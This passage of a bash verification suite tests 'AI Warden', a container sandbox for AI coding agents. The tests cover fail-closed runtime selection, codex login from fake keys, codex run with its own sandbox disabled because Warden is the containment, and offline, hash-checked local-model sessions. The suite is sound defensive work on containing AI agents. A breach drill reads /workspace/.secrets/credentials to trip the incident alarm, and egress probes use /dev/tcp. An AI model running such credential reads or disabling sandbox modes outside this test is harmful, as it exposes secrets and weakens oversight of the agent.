    # whole doctor right there - no posture checks, no summary, just rc=1.
    bad  "phase E8: doctor died at the disk check (no Summary) - every later check silently skipped"
    PHASE_FAILURES=$((PHASE_FAILURES + 1))
elif printf '%s' "$e8_out" | grep_quiet 'sufficient free disk space'; then
    bad  "phase E8: doctor passed the disk check although df returned nothing"
    PHASE_FAILURES=$((PHASE_FAILURES + 1))
elif printf '%s' "$e8_out" | grep_quiet 'could not measure free disk space'; then
    good "phase E8: with df failing, doctor says it could not measure disk space instead of passing it"
else
    bad  "phase E8: doctor said nothing about disk space: $(printf '%s' "$e8_out" | grep -i disk | tr '\n' ' ' | cut -c1-160)"
    PHASE_FAILURES=$((PHASE_FAILURES + 1))
fi

# =============================================================================
printf '\n%s=========== PHASE F: runtime fail-closed (gVisor plumbing) ==========%s\n' "$C_BOLD" "$C_RESET"
# =============================================================================
# WARDEN_RUNTIME lets a deployment run the sandbox under gVisor (runsc) or Kata.
# The failure to guard against is a --runtime that silently downgrades to runc
# when the requested runtime is missing: it would report itself hardened while
# enforcing nothing. So the guard must refuse an unavailable runtime, not fall back.
info "WARDEN_RUNTIME must be honoured or refused, never silently downgraded to runc"
printf '\n'

# F-func: assert_runtime() fails closed on a bogus runtime, accepts a valid one,
# forces nothing when unset. Sourced in a CHILD bash so warden-cli.sh's own
# `set -e`/readonly vars cannot leak into this suite (the phase-D lesson).
f_out="$(CLI="${SCRIPT_DIR}/warden-cli.sh" bash -c '
    . "$CLI"; set +eu; f=0
    if ( assert_runtime "warden-nonexistent-runtime" ) >/dev/null 2>&1; then echo "BOGUS-ACCEPTED"; f=$((f+1)); fi
    if ! assert_runtime "" >/dev/null 2>&1 || [ -n "$RESOLVED_RUNTIME" ]; then echo "EMPTY-BROKEN"; f=$((f+1)); fi
    if ! assert_runtime "runc" >/dev/null 2>&1 || [ "$RESOLVED_RUNTIME" != "runc" ]; then echo "RUNC-BROKEN"; f=$((f+1)); fi
    echo "FFAILS=$f"; exit $f' 2>&1)"
f_func_rc=$?
if [ "$f_func_rc" -eq 0 ]; then
    good "phase F: assert_runtime refuses an unknown runtime and accepts a valid one"
else
    bad  "phase F: assert_runtime is not fail-closed"
    note "         $(printf '%s' "$f_out" | grep -vE '^FFAILS' | tr '\n' ' ')"
    PHASE_FAILURES=$((PHASE_FAILURES + 1))
fi

# F-reflect: Docker actually applies and RECORDS the runtime it is handed.
# HostConfig.Runtime is the authority - it is what the container ran under - and
# it is how the wiring below could be caught silently ignoring the flag.
docker rm -f warden-verify-rt >/dev/null 2>&1 || true
docker run -d --name warden-verify-rt --runtime runc --entrypoint sleep "$AGENT_IMAGE" 10 >/dev/null 2>&1
rt_seen="$(docker inspect --format '{{.HostConfig.Runtime}}' warden-verify-rt 2>/dev/null || echo '?')"
docker rm -f warden-verify-rt >/dev/null 2>&1 || true
if [ "$rt_seen" = "runc" ]; then
    good "phase F: Docker records the runtime it is handed (HostConfig.Runtime=runc)"
else
    bad  "phase F: HostConfig.Runtime did not reflect --runtime (got '${rt_seen}')"
    PHASE_FAILURES=$((PHASE_FAILURES + 1))
fi

# F-e2e: the CLI itself must refuse an unavailable runtime and start NOTHING -
# not error out only after spinning up the proxy, and never fall through to runc.
RT_WS="${PROJECT_ROOT}/workspaces/.verify-rt-$$"
mkdir -p "$RT_WS"; chmod 0777 "$RT_WS" 2>/dev/null || true
WARDEN_RUNTIME="warden-nonexistent-runtime" NO_COLOR=1 \
    "${SCRIPT_DIR}/warden-cli.sh" run "$RT_WS" bash -c 'echo THIS MUST NOT RUN' >/dev/null 2>&1
rt_e2e_rc=$?
rt_ran="$(docker ps -aq --filter 'name=verify-rt' 2>/dev/null || true)"
[ -n "$rt_ran" ] && docker rm -f "$rt_ran" >/dev/null 2>&1
rm -rf "$RT_WS" 2>/dev/null || true
if [ "$rt_e2e_rc" -ne 0 ] && [ -z "$rt_ran" ]; then
    good "phase F: warden-cli refused an unavailable WARDEN_RUNTIME and started no sandbox"
else
    bad  "phase F: warden-cli did NOT fail closed (rc=${rt_e2e_rc}, leftover container='${rt_ran}')"
    PHASE_FAILURES=$((PHASE_FAILURES + 1))
fi

# F-passthrough: cmd_run must actually APPLY a valid non-default runtime to the
# agent - not just refuse bad ones. This is the silent-downgrade case: forget the
# `args+=(--runtime ...)` line and WARDEN_RUNTIME=runsc would run under runc with
# nothing to notice. runc can't prove it (it is the default anyway), so this uses
# runsc if present, else any other non-default runtime (e.g. nvidia) as a stand-in.
# Skips only where the daemon has no non-default runtime at all (some CI hosts).
alt_rt="$(docker info --format '{{range $k,$v := .Runtimes}}{{$k}} {{end}}' 2>/dev/null \
          | tr ' ' '\n' | grep -vxE 'runc|io.containerd.runc.v2' | grep -v '^$' | head -1)"
if [ -n "$alt_rt" ]; then
    RTP_WS="${PROJECT_ROOT}/workspaces/.verify-rtp-$$"
    mkdir -p "$RTP_WS"; chmod 0777 "$RTP_WS" 2>/dev/null || true
    ( WARDEN_SENTINEL=0 WARDEN_REQUIRE_PROXY=0 WARDEN_RUNTIME="$alt_rt" NO_COLOR=1 \
        "${SCRIPT_DIR}/warden-cli.sh" run "$RTP_WS" bash -- -lc 'sleep 20' >/dev/null 2>&1 ) &
    rtp_bg=$!
    rtp_seen=""; waited=0
    while [ "$waited" -lt 30 ]; do
        cid="$(docker ps -q --filter 'label=ai.warden.role=agent-sandbox' --filter 'name=verify-rtp' 2>/dev/null | head -1)"
        if [ -n "$cid" ]; then
            rtp_seen="$(docker inspect --format '{{.HostConfig.Runtime}}' "$cid" 2>/dev/null || echo '?')"
            docker rm -f "$cid" >/dev/null 2>&1 || true
            break
        fi
        sleep 1; waited=$((waited + 1))
    done
    wait "$rtp_bg" 2>/dev/null || true
    docker rm -f "$(docker ps -aq --filter 'name=verify-rtp' 2>/dev/null)" >/dev/null 2>&1 || true
    rm -rf "$RTP_WS" 2>/dev/null || true
    if [ "$rtp_seen" = "$alt_rt" ]; then
        good "phase F: warden-cli applies WARDEN_RUNTIME end-to-end (agent HostConfig.Runtime=${alt_rt})"
    else
        bad  "phase F: WARDEN_RUNTIME=${alt_rt} was not applied to the agent (saw '${rtp_seen:-none}')"
        PHASE_FAILURES=$((PHASE_FAILURES + 1))
    fi
else
    note "phase F: no non-default runtime available - cmd_run passthrough not exercised e2e (fail-closed + reflect still cover it)"
fi

# =============================================================================
printf '\n%s================= PHASE G: agent launch (codex) ==================%s\n' "$C_BOLD" "$C_RESET"
# =============================================================================
# `warden-cli.sh run <ws> codex` used to hand the user a codex that could do
# nothing, while looking fine:
#   - codex 0.154 ignores OPENAI_API_KEY in the environment ("Not logged in",
#     then 401 retry loops against api.openai.com), and
#   - its own sandbox needs bubblewrap, which the image does not have and which
#     could not create namespaces under cap-drop=ALL anyway: every shell command
#     failed "due to sandbox permissions" while `codex exec` still exited 0.
# The launcher must log codex in from OPENAI_API_KEY (read from the environment,
# never argv) and run it with sandbox_mode=danger-full-access, because AI Warden
# is the sandbox.
#
# Both halves are now MEASURED, and each is proven by making codex ACT:
#
#   G1  the key codex holds must TRACK the key warden passed it. Two different
#       fake keys must produce two different identity lines, each carrying its
#       own key. Matching one fixed sentence is not a measurement: `codex login
#       status` reworded itself from "Logged in using an API key - <key>"
#       (0.161.0) to "API key configured - <key>" (0.167.1) and CI went red for
#       three weeks on a cage that was working perfectly (2026-10-26, 11-02,
#       11-09). A line that follows our key cannot be satisfied by a reworded
#       constant - nor by a stale ~/.codex/auth.json, nor by a key that reached
#       the container from .env instead of the environment.
#   G2  sandbox_mode=danger-full-access must BITE. Our own "launching agent"
#       log line only proves we PASSED the flag - that is a label. `codex
#       sandbox -- <cmd>` makes codex act on it: under warden's flag the
#       command runs, and with a later `-c sandbox_mode="read-only"` (the last
#       -c wins) codex falls back to its own bubblewrap sandbox, which cannot
#       create a user namespace under cap-drop=ALL, so the SAME command is
#       refused. The label is printed beside the measurement, never instead.
#
# Asserted on output, never on rc (an agent CLI's exit code is not a state:
# `codex exec` exited 0 while every command inside it failed). Checked with
# FAKE keys: `codex login --with-api-key` only stores the key ("Authentication
# is checked when you send a request"), so this phase calls no API, spends
# nothing and needs no secret in CI.
G_WS="${PROJECT_ROOT}/workspaces/.verify-codex-$$"
mkdir -p "$G_WS"; chmod 0777 "$G_WS" 2>/dev/null || true

# Two fake keys differing in BOTH their first and last characters, so the
# masked form codex echoes back (0.167.1: first 8 + '***' + last 5) differs too.
G_KEY_A='sk-wardenA-drill-not-a-real-key-00000'
G_KEY_B='sk-zzzzzzB-drill-not-a-real-key-22222'

g_run() {
    local key="$1"; shift
    OPENAI_API_KEY="$key" NO_COLOR=1 "${SCRIPT_DIR}/warden-cli.sh" run "$G_WS" codex -- "$@" 2>&1
}
# codex's own output, with the CLI's chrome (warden lines, banner, ok/warn)
# stripped - so a failure note shows what codex said, not the box drawing (v22).
g_agent_out() { printf '%s' "$1" | grep -vE '^\[|^ *[|+]|^[[:space:]]*$'; }
# The identity line: the one line carrying an `sk-` string. It can only come
# from codex - the key never appears in the command, so the warden log (which
# echoes the whole command back) cannot supply one.
g_identity() { printf '%s' "$1" | grep 'sk-' | grep -v '^\[warden' | head -1; }
g_redact() { printf '%s' "$1" | sed -E 's/sk-[A-Za-z0-9_*-]+/sk-REDACTED/g'; }

g_out_a="$(g_run "$G_KEY_A" login status)"
g_out_b="$(g_run "$G_KEY_B" login status)"
g_id_a="$(g_identity "$g_out_a")"
g_id_b="$(g_identity "$g_out_b")"

if [ -z "$g_id_a" ] || [ -z "$g_id_b" ]; then
    bad  "phase G1: codex never reported holding a key - nothing was measured"
    note "         A: $(g_redact "$(g_agent_out "$g_out_a" | tr '\n' ' ')" | cut -c1-200)"
    note "         B: $(g_redact "$(g_agent_out "$g_out_b" | tr '\n' ' ')" | cut -c1-200)"
    PHASE_FAILURES=$((PHASE_FAILURES + 1))
elif [ "$g_id_a" = "$g_id_b" ]; then
    bad  "phase G1: codex reported the SAME identity for two different keys - the key it holds is not the one warden passed"
    note "         both runs: $(g_redact "$g_id_a" | cut -c1-200)"
    PHASE_FAILURES=$((PHASE_FAILURES + 1))
elif ! printf '%s' "$g_id_a" | grep_quiet -F "$(printf '%s' "$G_KEY_A" | cut -c1-6)" \
   || ! printf '%s' "$g_id_b" | grep_quiet -F "$(printf '%s' "$G_KEY_B" | cut -c1-6)"; then
    bad  "phase G1: codex's identity line does not carry the key warden passed it"
    note "         A: $(g_redact "$g_id_a" | cut -c1-200)"
    note "         B: $(g_redact "$g_id_b" | cut -c1-200)"
    PHASE_FAILURES=$((PHASE_FAILURES + 1))
else
    good "phase G1: warden-cli logs codex in from OPENAI_API_KEY - the identity codex reports tracks the key it was given"
    # The identity lines are redacted before printing, which hides the very
    # difference G1 asserted on - so name the two drill keys (fake, and literals
    # of this script) that produced them.
    note "         two different keys -> two different identities: A held $(printf '%s' "$G_KEY_A" | cut -c1-9)..., B held $(printf '%s' "$G_KEY_B" | cut -c1-9)..."
    note "         A: $(g_redact "$g_id_a")"
    note "         B: $(g_redact "$g_id_b")"
fi

# The marker is assembled at run time, so the literal string cannot appear in
# the command the warden log echoes back: `grep -qx` on it can only be
# satisfied by the sandboxed command's own output (v22).
G_PROBE_DFA='f="/tmp/warden-g-dfa-$$"; echo probe > "$f" && [ -s "$f" ] && printf "%s-%s\n" WARDEN DFAWROTE'
G_PROBE_RO='f="/tmp/warden-g-ro-$$"; echo probe > "$f" && [ -s "$f" ] && printf "%s-%s\n" WARDEN ROWROTE'

g_dfa_out="$(g_run "$G_KEY_A" sandbox -- bash -c "$G_PROBE_DFA")"
g_ro_out="$(g_run "$G_KEY_A" -c sandbox_mode="read-only" sandbox -- bash -c "$G_PROBE_RO")"

g_dfa_wrote=0; g_ro_wrote=0; g_label=0
printf '%s' "$g_dfa_out" | grep_quiet -x 'WARDEN-DFAWROTE' && g_dfa_wrote=1
printf '%s' "$g_ro_out"  | grep_quiet -x 'WARDEN-ROWROTE'  && g_ro_wrote=1
printf '%s' "$g_dfa_out" | grep_quiet 'launching agent .*sandbox_mode="danger-full-access"' && g_label=1

if [ "$g_dfa_wrote" = "1" ] && [ "$g_ro_wrote" = "0" ]; then
    good "phase G2: sandbox_mode=danger-full-access BITES - codex ran the command under warden's flag, and the same command was refused under a later -c sandbox_mode=read-only (label present: ${g_label})"
    note "         control (read-only) said: $(g_agent_out "$g_ro_out" | grep -iE 'bwrap|namespace|denied|permission' | head -1 | cut -c1-160)"
elif [ "$g_dfa_wrote" = "0" ]; then
    bad  "phase G2: codex could NOT run a command under warden's sandbox_mode=danger-full-access (dfa_wrote=0, ro_wrote=${g_ro_wrote}, label=${g_label}) - nothing was measured"
    note "         dfa: $(g_agent_out "$g_dfa_out" | tr '\n' ' ' | cut -c1-240)"
    PHASE_FAILURES=$((PHASE_FAILURES + 1))
else
    bad  "phase G2: codex's own sandbox did NOT refuse under -c sandbox_mode=read-only either, so warden's flag proves nothing (dfa_wrote=1, ro_wrote=1, label=${g_label})"
    note "         ro: $(g_agent_out "$g_ro_out" | tr '\n' ' ' | cut -c1-240)"
    PHASE_FAILURES=$((PHASE_FAILURES + 1))
fi

rmdir "${G_WS}/.secrets" 2>/dev/null || true
rm -rf "$G_WS" 2>/dev/null || true

# Run H before Docker-heavy phases on WSL2: native Docker path mapping is needed for the daemon log.
if [ "$PHASE_H_RAN_EARLY" -eq 0 ]; then
    run_phase_h
fi

printf '\n%s============== PHASE I: local-model session (offline) ============%s\n' "$C_BOLD" "$C_RESET"
# =============================================================================
# WARDEN_MODEL_MANIFEST=<manifest.json> turns `run` into a local-model session:
# the agent and a llama.cpp server share a private internal network and nothing
# else - no proxy, no route out - and no cloud key is forwarded. Checks are keyed
# to the threats in .ai/design-local-model.md (M1-M6). The model is a tiny PUBLIC
# GGUF (1.2 MB, pinned sha256) so CI can run this without anyone's private model.
info "a local-model session must be offline, keyless, hardened and leave nothing behind"
printf '\n'

I_URL="https://huggingface.co/ggml-org/models/resolve/main/tinyllamas/stories260K.gguf"
I_SHA="270cba1bd5109f42d03350f60406024560464db173c0e387d91f0426d3bd256d"
I_CACHE="${PROJECT_ROOT}/workspaces/.verify-model-cache"
I_WS="${PROJECT_ROOT}/workspaces/.verify-local-$$"
I_NAME="warden-sbx-.verify-local-$$"
mkdir -p "$I_CACHE" "$I_WS"; chmod 0777 "$I_WS" 2>/dev/null || true
i_sha() { sha256sum "$1" 2>/dev/null | cut -d' ' -f1; }
if [ "$(i_sha "${I_CACHE}/stories260K.gguf")" != "$I_SHA" ]; then
    # Git Bash's curl is a native Windows program: with MSYS_NO_PATHCONV set it
    # cannot write to a /d/... path, so path conversion is re-enabled for it.
    env -u MSYS_NO_PATHCONV -u MSYS2_ARG_CONV_EXCL         curl -sfL --retry 3 --max-time 120 -o "${I_CACHE}/stories260K.gguf" "$I_URL" || true
fi
i_leftovers() {  # containers or networks a session with this workspace left behind
    docker ps -aq --filter "name=verify-local-$$" 2>/dev/null
    docker network ls -q --filter "name=verify-local-$$" 2>/dev/null
}
i_fail() { bad "phase I: $*"; PHASE_FAILURES=$((PHASE_FAILURES + 1)); }

# I/M0: the entrypoint's offline posture is CHECKED, not assumed. Raw docker, so
# this proves the image, independent of how the CLI wires it.
docker run --rm --network "$INTERNAL_NET" --user 1001:1001 --cap-drop=ALL \
    --security-opt no-new-privileges:true --memory 1g --pids-limit 128 \
    --tmpfs "/run/warden:rw,nosuid,size=16m,uid=1001,gid=1001" \
    -e WARDEN_EGRESS=none --name warden-verify-i0 "$AGENT_IMAGE" \
    bash -c 'echo "this must never run"' >/dev/null 2>&1
i0a=$?
docker network rm warden-verify-i0-net >/dev/null 2>&1 || true
docker network create --internal warden-verify-i0-net >/dev/null 2>&1
i0b_out="$(docker run --rm --network warden-verify-i0-net --user 1001:1001 --cap-drop=ALL \
    --security-opt no-new-privileges:true --memory 1g --pids-limit 128 \
    --tmpfs "/run/warden:rw,nosuid,size=16m,uid=1001,gid=1001" \
    -e WARDEN_EGRESS=none --name warden-verify-i0 "$AGENT_IMAGE" \
    bash -c 'echo OFFLINE-SESSION-RAN' 2>&1)"
i0b=$?
docker network rm warden-verify-i0-net >/dev/null 2>&1 || true
if [ "$i0a" -eq 78 ]; then
    good "phase I (M0): WARDEN_EGRESS=none on a network that reaches the proxy refused to start (78)"
else
    i_fail "(M0) an 'offline' session that can reach the proxy was not refused (rc=${i0a})"
fi
if [ "$i0b" -eq 0 ] && printf '%s' "$i0b_out" | grep_quiet 'OFFLINE-SESSION-RAN' \
   && printf '%s' "$i0b_out" | grep_quiet 'egress             : none'; then
    good "phase I (M0): a truly offline session starts and says so (egress: none)"
else
    i_fail "(M0) a truly offline session did not start cleanly (rc=${i0b})"
    note "         $(printf '%s' "$i0b_out" | grep -E 'FATAL|egress' | tr '\n' ' ' | cut -c1-240)"
fi

if [ "$(i_sha "${I_CACHE}/stories260K.gguf")" != "$I_SHA" ]; then
    i_fail "could not fetch the pinned test model (${I_URL}) - CLI checks not run"
else
    printf '{"schema": "warden-model-lab/manifest/1", "model_name": "verify-tiny", "gguf_file": "stories260K.gguf", "gguf_sha256": "%s"}\n' \
        "$I_SHA" > "${I_CACHE}/manifest.json"

    # I/M1 M3 M4 M6 + e2e: one real session through the CLI. Fake cloud keys are
    # exported on purpose: none of them may reach the agent (M3).
    i_probe='
        r() { if timeout 3 bash -c "</dev/tcp/$1/$2" 2>/dev/null; then echo reachable; else echo unreachable; fi; }
        echo "I-proxy=$(r warden-egress-proxy 3128)"
        echo "I-direct=$(r 1.1.1.1 443)"
        echo "I-keys=${OPENAI_API_KEY:-}|${ANTHROPIC_API_KEY:-}|${GEMINI_API_KEY:-}"
        c() { curl -s -o /dev/null -w "%{http_code}" --max-time 10 -X "$1" "http://warden-model:8080$2" -H "Content-Type: application/json" -d "{}"; }
        echo "I-ep=root:$(c GET /) slots:$(c GET /slots) props:$(c POST /props)"
        echo "I-chat=$(curl -s -o /dev/null -w "%{http_code}" --max-time 60 http://warden-model:8080/v1/chat/completions -H "Content-Type: application/json" -d "{\"messages\":[{\"role\":\"user\",\"content\":\"hi\"}],\"max_tokens\":8}")"
        sleep 6'
    ( OPENAI_API_KEY="sk-warden-drill-openai-not-real" ANTHROPIC_API_KEY="sk-ant-warden-drill-not-real" \
      GEMINI_API_KEY="warden-drill-gemini-not-real" WARDEN_MODEL_MANIFEST="${I_CACHE}/manifest.json" NO_COLOR=1 \
        "${SCRIPT_DIR}/warden-cli.sh" run "$I_WS" bash -- -c "$i_probe" > "${I_CACHE}/run1.log" 2>&1
      echo "$?" > "${I_CACHE}/run1.rc" ) &
    i_bg=$!
    i_model=""; waited=0
    while [ "$waited" -lt 90 ] && [ -z "$i_model" ]; do
        i_model="$(docker ps -q --filter 'label=ai.warden.role=model-server' --filter "label=ai.warden.agent=${I_NAME}" 2>/dev/null | head -1)"
        sleep 1; waited=$((waited + 1))
    done
    i_hard=""; i_mnet=""
    if [ -n "$i_model" ]; then
        # M6: least privilege, from Docker's record and from the kernel's.
        i_hard="$(docker inspect -f 'user={{.Config.User}} ro={{.HostConfig.ReadonlyRootfs}} capadd={{.HostConfig.CapAdd}} capdrop={{.HostConfig.CapDrop}} sec={{.HostConfig.SecurityOpt}}' "$i_model" 2>/dev/null)"
        i_hard="${i_hard} $(docker exec "$i_model" sh -c 'grep -E "^(CapEff|NoNewPrivs):" /proc/1/status | sed -E "s/:[[:space:]]+/=/" | tr "\n" " "' 2>/dev/null)"
        # M1: the model container itself has no way out either.
        i_mnet="$(docker exec "$i_model" sh -c 'for t in warden-egress-proxy:3128 1.1.1.1:443; do if curl -s -o /dev/null --max-time 3 "http://$t"; then echo "$t=reachable"; else echo "$t=unreachable"; fi; done' 2>/dev/null | tr '\n' ' ')"
    fi
    wait "$i_bg" 2>/dev/null || true
    i1_rc="$(cat "${I_CACHE}/run1.rc" 2>/dev/null || echo '?')"
    i1_out="$(cat "${I_CACHE}/run1.log" 2>/dev/null)"
    i1_left="$(i_leftovers)"

    if [ -z "$i_model" ]; then
        i_fail "no model container ever appeared for the session (rc=${i1_rc})"
        note "         $(printf '%s' "$i1_out" | grep -E 'fail|FATAL|refus' | tr '\n' ' ' | cut -c1-240)"
    else
        if printf '%s' "$i1_out" | grep_quiet 'I-proxy=unreachable' && printf '%s' "$i1_out" | grep_quiet 'I-direct=unreachable' \
           && [ "$i_mnet" = "warden-egress-proxy:3128=unreachable 1.1.1.1:443=unreachable " ]; then
            good "phase I (M1): agent and model are offline - neither reaches the proxy nor the internet"
        else
            i_fail "(M1) the session is not offline: agent=[$(printf '%s' "$i1_out" | grep -E '^I-(proxy|direct)=' | tr '\n' ' ')] model=[${i_mnet}]"
        fi
        # The only key inside is the CLI's inert placeholder (aider needs some value).
        if printf '%s' "$i1_out" | grep_quiet -x 'I-keys=warden-local-no-key||'; then
            good "phase I (M3): no cloud API key reached the agent (host had three exported)"
        else
            i_fail "(M3) a cloud key reached the local-model session: $(printf '%s' "$i1_out" | grep '^I-keys=' | sed -E 's/(sk-[a-z-]*)[A-Za-z0-9_-]*/\1***/g')"
        fi
        if printf '%s' "$i1_out" | grep_quiet '^I-ep=root:404 slots:501 props:501'; then
            good "phase I (M4): the model server's web UI, /slots and POST /props are off"
        else
            i_fail "(M4) model server endpoints exposed: $(printf '%s' "$i1_out" | grep '^I-ep=')"
        fi
        case "$i_hard" in
            *"user=65534:65534 ro=true capadd=[] capdrop=[ALL] sec=[no-new-privileges:true]"*"CapEff=0000000000000000"*"NoNewPrivs=1"*)
                good "phase I (M6): model server runs as 65534, read-only, no capabilities, no-new-privileges" ;;
            *)  i_fail "(M6) model server hardening missing: ${i_hard}" ;;
        esac
        if printf '%s' "$i1_out" | grep_quiet '^I-chat=200'; then
            good "phase I: the agent reached the model over the private network (chat completion 200)"
        else
            i_fail "agent could not use the model: $(printf '%s' "$i1_out" | grep '^I-chat=')"
        fi
    fi
    # Only meaningful if a model container existed - otherwise "nothing left" is vacuous.
    if [ -n "$i_model" ] && [ "$i1_rc" = "0" ] && [ -z "$i1_left" ]; then
        good "phase I (M5): a clean session (exit 0) left no model container or network behind"
    else
        i_fail "(M5) after exit ${i1_rc} leftovers remain: $(printf '%s' "$i1_left" | tr '\n' ' ')"
    fi

    # M5 on the breach path: the tripwire still works offline, and cleanup still runs.
    if [ "$RUN_BREACH" = "1" ]; then
        i2_out="$(WARDEN_MODEL_MANIFEST="${I_CACHE}/manifest.json" NO_COLOR=1 \
            "${SCRIPT_DIR}/warden-cli.sh" run "$I_WS" bash -- -c 'cat /workspace/.secrets/credentials >/dev/null; sleep 20' 2>&1)"
        i2_rc=$?
        i2_left="$(i_leftovers)"
        rm -f "${I_WS}"/WARDEN_SECURITY_INCIDENT*.json 2>/dev/null || true
        # "Nothing left" only counts if the model really started (else it is vacuous).
        if [ "$i2_rc" -eq 99 ] && [ -z "$i2_left" ] && printf '%s' "$i2_out" | grep_quiet 'local model ready'; then
            good "phase I (M5): a breach in a local-model session exits 99 and leaves nothing behind"
        else
            i_fail "(M5) breach path: rc=${i2_rc}, leftovers: $(printf '%s' "$i2_left" | tr '\n' ' ')"
        fi
    else
        note "  SKIP phase I (M5): the breach path (--no-breach)"
    fi

    # M5 (visibility): a model server left behind by a hard-killed CLI (no trap ran)
    # keeps its RAM - and a GPU, in GPU mode. `status` must show it, flagged as
    # orphaned, instead of "none running". Created through the real start_model.
    i7_name="warden-sbx-.verify-orphan-$$"
    i7_cli() { CLI="${SCRIPT_DIR}/warden-cli.sh" MF="${I_CACHE}/stories260K.gguf" N="$i7_name" F="$1" \
        bash -c '. "$CLI"; set +eu; MODEL_FILE="$MF"; "$F" "$N"' >/dev/null 2>&1; }
    i7_cli start_model
    i7_seen="$(docker ps -q --filter 'label=ai.warden.role=model-server' --filter "label=ai.warden.agent=${i7_name}" 2>/dev/null)"
    i7_status="$(NO_COLOR=1 "${SCRIPT_DIR}/warden-cli.sh" status 2>&1)"
    i7_cli stop_model
    i7_left="$(docker ps -aq --filter "name=verify-orphan-$$" 2>/dev/null; docker network ls -q --filter "name=verify-orphan-$$" 2>/dev/null)"
    i7_line="$(printf '%s\n' "$i7_status" | grep -F "${i7_name}-model")"
    if [ -n "$i7_seen" ] && printf '%s' "$i7_line" | grep_quiet 'ORPHANED' && [ -z "$i7_left" ]; then
        good "phase I (M5): 'status' shows a model server orphaned by a hard-killed CLI (not 'none running')"
    else
        i_fail "(M5) orphaned model server: existed=$([ -n "$i7_seen" ] && echo yes || echo no), status line='${i7_line}', leftovers after cleanup: $(printf '%s' "$i7_left" | tr '\n' ' ')"
    fi

    # M2: one flipped byte in the model file -> refuse (78) before creating anything.
    cp "${I_CACHE}/stories260K.gguf" "${I_CACHE}/tampered.gguf"
    printf 'X' | dd of="${I_CACHE}/tampered.gguf" bs=1 seek=4096 conv=notrunc 2>/dev/null
    sed "s/stories260K.gguf/tampered.gguf/" "${I_CACHE}/manifest.json" > "${I_CACHE}/tampered.json"
    WARDEN_MODEL_MANIFEST="${I_CACHE}/tampered.json" NO_COLOR=1 \
        "${SCRIPT_DIR}/warden-cli.sh" run "$I_WS" bash -- -c 'echo THIS MUST NOT RUN' >/dev/null 2>&1
    i3_rc=$?
    i3_left="$(i_leftovers)"
    if [ "$i3_rc" -eq 78 ] && [ -z "$i3_left" ]; then
        good "phase I (M2): a model file that does not match its manifest sha256 was refused (78), nothing started"
    else
        i_fail "(M2) tampered model: rc=${i3_rc}, leftovers: $(printf '%s' "$i3_left" | tr '\n' ' ')"
    fi

    # M2b: a manifest INSIDE the workspace is refused - the agent could rewrite
    # the model and its hash together, which would make the sha256 check a lie.
    mkdir -p "${I_WS}/model"
    cp "${I_CACHE}/stories260K.gguf" "${I_CACHE}/manifest.json" "${I_WS}/model/"
    WARDEN_MODEL_MANIFEST="${I_WS}/model/manifest.json" NO_COLOR=1         "${SCRIPT_DIR}/warden-cli.sh" run "$I_WS" bash -- -c 'echo THIS MUST NOT RUN' >/dev/null 2>&1
    i6_rc=$?
    i6_left="$(i_leftovers)"
    rm -rf "${I_WS}/model"
    if [ "$i6_rc" -eq 78 ] && [ -z "$i6_left" ]; then
        good "phase I (M2): a model manifest inside the workspace (agent-writable) was refused (78)"
    else
        i_fail "(M2) manifest inside the workspace: rc=${i6_rc}, leftovers: $(printf '%s' "$i6_left" | tr '\n' ' ')"
    fi

    # aider-local: wired to the local server, and refused without a manifest.
    i4_out="$(WARDEN_MODEL_MANIFEST="${I_CACHE}/manifest.json" NO_COLOR=1 \
        "${SCRIPT_DIR}/warden-cli.sh" run "$I_WS" aider-local -- --version 2>&1)"
    i4_rc=$?
    ( unset WARDEN_MODEL_MANIFEST; NO_COLOR=1 "${SCRIPT_DIR}/warden-cli.sh" run "$I_WS" aider-local -- --version >/dev/null 2>&1 )
    i5_rc=$?
    i5_left="$(i_leftovers)"
    i4_wired=0
    if printf '%s' "$i4_out" | grep_quiet 'launching agent .*aider .*--openai-api-base http://warden-model:8080/v1'; then i4_wired=1; fi
    if [ "$i4_rc" -eq 0 ] && [ "$i4_wired" = "1" ] && [ "$i5_rc" -ne 0 ] && [ -z "$i5_left" ]; then
        good "phase I: aider-local launches aider against http://warden-model:8080/v1, and refuses without a manifest"
    else
        i_fail "aider-local wiring: with manifest rc=${i4_rc}, without rc=${i5_rc}"
        note "         $(printf '%s' "$i4_out" | grep -E 'launching agent|fail' | tr '\n' ' ' | cut -c1-240)"
    fi

    # aider-local offline start: without metadata for the local alias, aider fetches
    # litellm's price list from GitHub on every start (a ProxyError offline). The
    # CLI hands it metadata instead. `--exit` builds the model and stops; the Model
    # line proves aider got that far. "Loaded model metadata from" is NOT proof - it
    # also lists aider's bundled file - so check the metadata aider holds for the
    # model: {} before the fix, the session's context size after it.
    i8_out="$(WARDEN_MODEL_MANIFEST="${I_CACHE}/manifest.json" NO_COLOR=1 \
        "${SCRIPT_DIR}/warden-cli.sh" run "$I_WS" aider-local -- --no-git --exit --verbose --no-show-release-notes 2>&1)"
    i8_rc=$?
    if [ "$i8_rc" -eq 0 ] && printf '%s' "$i8_out" | grep_quiet '^Model: openai/warden-local' \
       && printf '%s' "$i8_out" | grep_quiet '"max_input_tokens": 8192' \
       && ! printf '%s' "$i8_out" | grep_quiet 'raw.githubusercontent.com'; then
        good "phase I: aider-local knows the local model (max_input_tokens 8192) and starts without a GitHub fetch"
    else
        i8_diag="$(printf '%s' "$i8_out" | grep -E 'Model metadata|Model settings|max_input_tokens|Model: openai|raw.githubusercontent.com|release notes|[Ee]rror' | grep -v 'launching agent' | grep -v 'agent      :' | tr '\n' ' ' | cut -c1-2400 || true)"
        i_fail "aider-local offline start: rc=${i8_rc} ${i8_diag}"
    fi
    rm -f "${I_CACHE}/tampered.gguf" "${I_CACHE}/tampered.json" "${I_CACHE}"/run1.* 2>/dev/null || true
fi
rm -rf "$I_WS" 2>/dev/null || true

# =============================================================================
printf '\n%s============== PHASE J: GPU model server (opt-in) ================%s\n' "$C_BOLD" "$C_RESET"
# =============================================================================
# WARDEN_MODEL_GPU=1 serves the local model from llama.cpp's CUDA build with
# --gpus all. That build silently falls back to the CPU when it sees no usable
# GPU ("no usable GPU found, --gpu-layers option will be ignored") and still
# turns healthy - a "GPU session" that is not one. So GPU mode must be proven
# from the server's own load log, or refused. The GPU goes to the model server
# only, never to the agent (M7 in .ai/design-local-model.md). One side of this
# phase needs a GPU and the other needs none: each host runs the side it can
# and prints SKIP for the other (this box: GPU; CI: none).
info "WARDEN_MODEL_GPU=1 must be proven on the GPU or refused - never a silent CPU fallback"
printf '\n'
j_fail() { bad "phase J: $*"; PHASE_FAILURES=$((PHASE_FAILURES + 1)); }
J_WS="${PROJECT_ROOT}/workspaces/.verify-gpu-$$"
J_NAME="warden-sbx-.verify-gpu-$$"
